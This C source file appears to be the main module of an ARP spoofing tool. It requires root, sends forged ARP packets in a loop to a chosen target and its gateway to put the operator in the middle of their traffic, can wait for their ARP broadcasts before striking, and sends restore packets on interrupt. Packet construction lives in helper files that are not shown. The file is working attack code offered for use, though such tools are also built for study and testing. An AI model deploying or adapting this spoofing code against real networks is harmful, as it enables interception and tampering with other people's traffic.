# include "arp_spoof.h"

int	g_run = true;

static void handle_sigint(int sig)
{
	(void)sig;
	g_run = false;
}

static void setup_signal(t_data *data)
{
	struct sigaction	sa;

	sa.sa_handler = handle_sigint;
	sigemptyset(&sa.sa_mask);
	sa.sa_flags = 0;
	if (sigaction(SIGINT, &sa, NULL) == -1)
		error_exit(data, "sigaction", true);
}

static void restore(char *target, t_data *data, struct sockaddr_ll *dest_addr, uint8_t *payload, size_t payload_len)
{
	int i = -1;

	pid_t pid = fork();
	if (pid == -1)
        error_exit(data, "fork failed", false);
	if (pid == 0)
	{
		printf("Start Restoring %s...\n", target);
		while (++i < 3)
		{
			ssize_t bytes = sendto(data->socket_fd, payload, payload_len, 0, (struct sockaddr *)dest_addr, sizeof(*dest_addr));
			if (bytes < 0)
				exit(EXIT_FAILURE);
			usleep(data->sleep_time);
		}
		exit(EXIT_SUCCESS);
	}

}

static void spoof(char *target, t_data *data, struct sockaddr_ll *dest_addr, uint8_t *payload, size_t payload_len)
{
	pid_t pid = fork();
	if (pid == -1)
        error_exit(data, "fork failed", false);
	if (pid == 0)
	{
		printf("Start Spoofing %s...\n", target);
		while (g_run)
		{
			ssize_t bytes = sendto(data->socket_fd, payload, payload_len, 0, (struct sockaddr *)dest_addr, sizeof(*dest_addr));
			if (bytes < 0)
				exit(EXIT_FAILURE);
			if (!data->p)
				break;
			usleep(data->sleep_time);
		}
		if (!strcmp(target, "Target"))
			restore(target, data, dest_addr, data->target_restore_payload, sizeof(data->target_restore_payload));
		else
			restore(target, data, dest_addr, data->gateway_restore_payload, sizeof(data->gateway_restore_payload));
		exit(EXIT_SUCCESS);
	}
}

static bool validate_arp_sender(bool v, uint8_t *broadcast_ref, char *res_buf, uint8_t *sender_mac, uint8_t *dest_ip)
{
	struct ethhdr	*eth_hdr = (struct ethhdr *)res_buf;
	
	// check if sender sends broadcast
	if (memcmp(eth_hdr->h_source, sender_mac, sizeof(eth_hdr->h_source))
		|| memcmp(eth_hdr->h_dest, broadcast_ref, sizeof(eth_hdr->h_source))
		|| ntohs(eth_hdr->h_proto) != ETH_P_ARP)
		return false;
	
	// check if sender wants to get information about dest
	t_arp_ip4v *arp_packet = (t_arp_ip4v *)(res_buf + sizeof(struct ethhdr));
	if (memcmp(&arp_packet->target_ip, dest_ip, 4) || ntohs(arp_packet->arphdr.ar_op) != ARPOP_REQUEST)
		return false;
	
	char str_sender_ip[INET_ADDRSTRLEN], str_dest_ip[INET_ADDRSTRLEN];
	inet_ntop(AF_INET, &arp_packet->sender_ip, str_sender_ip, INET_ADDRSTRLEN);
	inet_ntop(AF_INET, &arp_packet->target_ip, str_dest_ip, INET_ADDRSTRLEN);
	printf("ARP broadcast received from %s asking about %s\n", str_sender_ip, str_dest_ip);
	if (v)
		print_arp_packet(arp_packet);
	return true;
}

static void wait_for_arp_broadcast(t_data *data)
{
	char	res_buf[42];
	bool validate_target = false, validate_gateway = false;
	bool printed_gateway = false, printed_target = false, printed_both = false;

	while (g_run)
	{
		if (validate_gateway && validate_target)
			return;
		else if (validate_gateway && !printed_gateway)
		{
			printf("Waiting for Gateway`s ARP broadcast...\n");
			printed_gateway = true;
		}
		else if (validate_target && !printed_target)
		{
			printf("Waiting for Target`s ARP broadcast...\n");
			printed_target = true;
		}
		else if (!printed_both)
		{
			printf("Waiting for Gateway`s or Target`s ARP broadcast...\n");
			printed_both = true;
		}
		ssize_t bytes = recvfrom(data->socket_fd, res_buf, sizeof(res_buf), 0, NULL, NULL);
		if (bytes < 0)
		{
			if (errno == EINTR)
				return ;
			else if (errno == EAGAIN || errno == EWOULDBLOCK)
				continue;
			else
				error_exit(data, "recvfrom", true);      
		}
		if (!validate_target && validate_arp_sender(data->v, data->broadcast_ref, res_buf, data->target_mac, data->gate_ip))
		{
			spoof("Target", data, &data->target_addr, data->target_payload, sizeof(data->target_payload));
			validate_target = true;
		}
		if (!validate_gateway && validate_arp_sender(data->v, data->broadcast_ref, res_buf, data->gate_mac, data->target_ip))
		{
			spoof("Gateway", data, &data->gate_addr, data->gateway_payload, sizeof(data->gateway_payload));
			validate_gateway = true;
		}
	}
}


int main(int argc, char **argv)
{
	t_data data;

	memset(&data, 0, sizeof(t_data));
	if (getuid() != 0)
		error_exit(&data, "root privileges are required.", false);
	parse_args(&data, argc, argv);
	print_setup(&data);
	setup_signal(&data);
	init_spoof(&data);
	if (data.w)
		wait_for_arp_broadcast(&data);
	else
	{
		spoof("Target", &data, &data.target_addr, data.target_payload, sizeof(data.target_payload));
		spoof("Gateway", &data, &data.gate_addr, data.gateway_payload, sizeof(data.gateway_payload));
	}
	while (wait(NULL) > 0)
    	;
	success_exit(&data);
}